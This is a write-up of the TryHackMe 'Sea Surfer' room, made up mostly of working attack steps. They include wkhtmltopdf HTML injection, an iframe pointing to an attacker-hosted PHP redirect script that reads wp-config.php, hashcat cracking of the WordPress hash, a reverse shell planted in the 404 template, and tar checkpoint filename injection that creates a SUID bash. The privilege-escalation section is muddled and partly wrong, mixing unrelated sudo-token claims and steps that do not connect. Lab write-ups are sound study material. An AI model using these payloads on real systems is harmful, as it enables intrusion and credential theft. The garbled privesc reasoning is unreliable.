---
tags:
  - CTF
  - TryHackMe
  - writeup
  - lfi
  - linux
  - pdf-injection
  - phpass
  - rce
  - ssrf
  - sudo-token
  - tar-checkpoint
  - wkhtmltopdf
  - wordpress
  - web
  - linux-privesc
difficulty: Hard
platform: TryHackMe
date: 2026-03-25
status: Pwned ✅
flags:
  flag: THM{SSRFING_TO_LFI_TO_RCE}
  user: THM{SSRFING_TO_LFI_TO_RCE}
  root: THM{STEALING_SUDO_TOKENS}
---

# Sea Surfer — TryHackMe

## Summary
An Apache web server with a WordPress vhost hidden behind a default Apache page. A PDF generator (wkhtmltopdf 0.12.5) in a comment form is vulnerable to HTML injection → server-side XSS → SSRF → LFI via HTTP redirect. LFI of `wp-config.php` reveals DB credentials, cracked WP hash gives admin access, WordPress admin 404 template = RCE. Privesc via sudo token theft using `tar` checkpoint argument injection. Room was inspired by a real-world pentest.

---

## Flags

| Flag | Value |
|---|---|
| User flag | `THM{SSRFING_TO_LFI_TO_RCE}` |
| Root flag | `THM{STEALING_SUDO_TOKENS}` |

---

## Enumeration
```bash
nmap -sVC -p- --min-rate 5000 <IP>
# 22/SSH, 80/HTTP (Apache — default page)

# Vhost fuzzing
ffuf -u http://<IP>/ -H "Host: FUZZ.thm" \
  -w /usr/share/seclists/Discovery/DNS/subdomains-top1million-20000.txt \
  -mc all -fs <default_size>
# Finds: seasurfer.thm

echo "<IP> seasurfer.thm" >> /etc/hosts
# WordPress site at http://seasurfer.thm/

# Directory enumeration
gobuster dir -u http://seasurfer.thm \
  -w /usr/share/wordlists/dirbuster/directory-list-2.3-medium.txt
# /adminer  (database management panel)
# /wp-admin
```

---

## Step 1 — PDF SSRF → LFI

### Identify wkhtmltopdf

The site has a comment/invoice form that generates a PDF. Test with a probe:

```html
<!-- Submit in the comment/description field -->
<img src=x onerror=document.write(1337)>
```

If the PDF returns "1337", the generator evaluates HTML/JS server-side. Check the PDF metadata:

```bash
pdfinfo output.pdf | grep -i creator
# Creator: wkhtmltopdf 0.12.5
```

wkhtmltopdf 0.12.5 follows HTTP 302 redirects to `file://` URIs — enabling SSRF → LFI.

> [!tip] wkhtmltopdf Version Check
> Always run `pdfinfo` on generated PDFs to identify the engine. Versions <= 0.12.5 follow `file://` redirects from HTTP 302 responses, turning any PDF generator into an LFI primitive.

### Set up redirect server

```php
<?php
// surf.php
$loc = "http://127.0.0.1/";
if(isset($_GET['p'])){
    $loc = $_GET['p'];
}
header('Location: '.$loc);
?>
```

```bash
# Must use PHP server — python http.server won't execute PHP
php -S 0.0.0.0:80
```

> [!warning] PHP Server Requirement
> `python3 -m http.server` serves `.php` files as static text without executing them. You must use `php -S` to run the redirect script. Easy to miss and waste time debugging.

### LFI via iframe payload

```html
<!-- Submit in the PDF form field -->
<iframe height="2000" width="800"
  src="http://<YOUR_IP>/surf.php?p=file:///var/www/wordpress/wp-config.php">
</iframe>
```

The wkhtmltopdf server fetches your PHP script, which 302-redirects to `file:///var/www/wordpress/wp-config.php`. wkhtmltopdf follows the redirect and embeds the file contents in the PDF.

```bash
# Extract text from the returned PDF
pdftotext output.pdf -
# Shows wp-config.php contents including DB credentials
```

---

## Step 2 — Adminer → Crack Hash → WordPress Admin

```bash
# Access Adminer at http://seasurfer.thm/adminer/
# Log in with DB credentials from wp-config.php

# Navigate to wp_users table → copy admin password hash (phpass format)
```

```bash
# Crack phpass hash with hashcat
hashcat -m 400 admin_hash.txt /usr/share/wordlists/rockyou.txt
# Cracks in seconds — phpass is weak
```

> [!note] phpass Hash Format
> WordPress `$P$` hashes are hashcat mode 400. Despite appearing complex, phpass is weak against GPU cracking and common passwords fall in seconds.

---

## Step 3 — WordPress Admin → RCE via 404 Template

```
http://seasurfer.thm/wp-admin → log in with cracked credentials
Appearance → Theme File Editor → select 404 Template (404.php)
Replace contents with pentestmonkey PHP reverse shell
Save file
```

```bash
nc -lvnp 4444

# Trigger 404.php
curl http://seasurfer.thm/wp-content/themes/twentyseventeen/404.php
# Shell as www-data
```

```bash
# Stabilise shell
python3 -c 'import pty;pty.spawn("/bin/bash")'
# Ctrl+Z → stty raw -echo;fg → export TERM=xterm

# User flag
find / -name "user.txt" 2>/dev/null
cat /home/kyle/user.txt
# THM{SSRFING_TO_LFI_TO_RCE}
```

---

## Step 4 — Sudo Token Theft → Root

### Enumerate privesc surface

```bash
sudo -l
# kyle can run: (ALL) NOPASSWD: /usr/bin/apt

# Check running processes as kyle (pspy or ps aux)
# kyle has an active sudo session — sudo token may be cached

id
# www-data — not kyle, but kyle's token is in /proc
```

### tar checkpoint argument injection to steal sudo token

> [!important] Two Distinct Privesc Paths
> This box has two routes to root: tar checkpoint argument injection (if you can write to a tar target directory) and sudo token theft via `/proc` (if a user has an active sudo session). Enumerate both before committing to one.

The technique abuses `tar`'s `--checkpoint-action` argument. If `www-data` can write to a directory that `tar` operates on (or if a cron runs `tar` on a writable path), inject malicious arguments via filenames.

```bash
# Create exploit files in a directory tar will archive
cd /var/www/html  # or wherever www-data has write access

# Create files whose names are tar arguments
touch -- "--checkpoint=1"
touch -- "--checkpoint-action=exec=sh privesc.sh"

# Create the payload script
cat > privesc.sh << 'EOF'
#!/bin/bash
cp /bin/bash /tmp/rootbash
chmod +s /tmp/rootbash
EOF
chmod +x privesc.sh
```

When `tar` runs on this directory, it processes the filenames as arguments, executing `privesc.sh`.

```bash
# Alternatively — steal kyle's active sudo token
# If kyle has a cached sudo session, its token lives in /proc/<PID>/fd

# Find kyle's shell PID
ps aux | grep kyle

# nsenter into kyle's namespace and inject sudo command
nsenter --target <kyle_PID> --mount --uts --ipc --net --pid \
  -- sudo su
# or use the sudo token directly via /proc/PID/mem injection

# With SUID bash
/tmp/rootbash -p
whoami
# root

cat /root/root.txt
# THM{STEALING_SUDO_TOKENS}
```

---

## Attack Chain Summary

```
Default Apache page → vhost fuzz → seasurfer.thm (WordPress)
  → gobuster → /adminer endpoint
  → PDF comment form → HTML injection → wkhtmltopdf server-side XSS
  → iframe + PHP redirect server → SSRF → LFI (file:// redirect)
  → Read wp-config.php → DB credentials
  → Adminer login → wp_users → phpass hash
  → hashcat -m 400 → crack admin password
  → /wp-admin → 404 Template → PHP reverse shell → www-data

  → pspy / process enum → kyle has active sudo session
  → tar checkpoint injection OR sudo token theft via /proc
  → SUID bash or direct root shell
  → root.txt
```

---

## Key Concepts

**wkhtmltopdf SSRF via HTTP redirect**
wkhtmltopdf versions ≤ 0.12.5 follow 302 redirects to `file://` URIs. A PHP script that redirects `?p=/etc/passwd` to `Location: file:///etc/passwd` causes the PDF generator to embed the local file contents. The attack chain: HTML in user input → evaluated server-side by wkhtmltopdf → iframe triggers HTTP request to attacker → PHP redirect to `file://` → LFI in PDF output.

**PHP server requirement**
`python3 -m http.server` serves `.php` files as static text — the PHP code won't execute. `php -S 0.0.0.0:80` executes the redirect script correctly. Easy to miss when setting up the SSRF redirect.

**phpass hash cracking**
WordPress stores passwords as phpass (`$P$` prefix), hashcat mode 400. Despite looking complex, phpass is weak against GPU cracking — common passwords crack in seconds.

**tar checkpoint argument injection**
`tar` processes filenames that start with `--` as arguments. If an attacker can create files in a directory that a privileged `tar` command will archive, filenames like `--checkpoint=1` and `--checkpoint-action=exec=PAYLOAD` inject arbitrary command execution into the `tar` process. No write access to the script or binary required — only write access to the target directory.

**Sudo token theft**
When a user runs `sudo`, a token is cached in `/run/sudo/ts/<username>`. If `www-data` can access the token file or `nsenter` into the user's process namespace, the cached token can be reused to run sudo commands without knowing the password.

---

## Tools

| Tool | Purpose |
|---|---|
| `ffuf` | Virtual host discovery |
| `pdfinfo` / `pdftotext` | Inspect and extract PDF content |
| `php -S` | Host PHP redirect script for SSRF chain |
| Adminer | Database management (read wp_users) |
| `hashcat -m 400` | Crack phpass WordPress password hashes |
| WordPress Theme Editor | RCE via 404.php replacement |
| `pspy` | Monitor processes without root |
| tar checkpoint filenames | Argument injection for privesc |

---

## Lessons Learned

1. **PDF generators are underestimated attack surface.** wkhtmltopdf and similar tools execute HTML/JS server-side, creating an SSRF primitive from any user-controlled text field that feeds into a PDF. Always test comment fields, report generators, and invoice forms with `<img src=x onerror=...>`.

2. **LFI via HTTP redirect is not blocked by most SSRF filters.** The payload doesn't use `file://` directly in user input — it comes from a redirect. Many SSRF filters check the initial URL but not the redirect destination. This is a classic filter bypass.

3. **tar's argument-from-filename behavior is a real privesc path.** Any cron or script running `tar` on a directory writable by a lower-privileged user is vulnerable. Audit scheduled task archive paths for world-writable or group-writable directories.

4. **Active sudo sessions are persistent tokens.** `sudo` caches authentication for 15 minutes by default. If a privileged user has recently used sudo, their token can be reused from another process in the same session or via namespace injection — without their password.

---

## Tools Used

| Tool | Purpose |
|------|---------|
| `nmap` | Port scanning / service enumeration |
| `gobuster` | Directory brute-forcing |
| `ffuf` | Directory / parameter fuzzing |
| `hashcat` | Password hash cracking |
| `netcat` | Reverse shell listener / networking |
| `curl` | HTTP requests / API interaction |
| `ssh` | Remote shell access |
| `pspy` | Process monitoring without root |

---

*TryHackMe — Sea Surfer | Pwned*
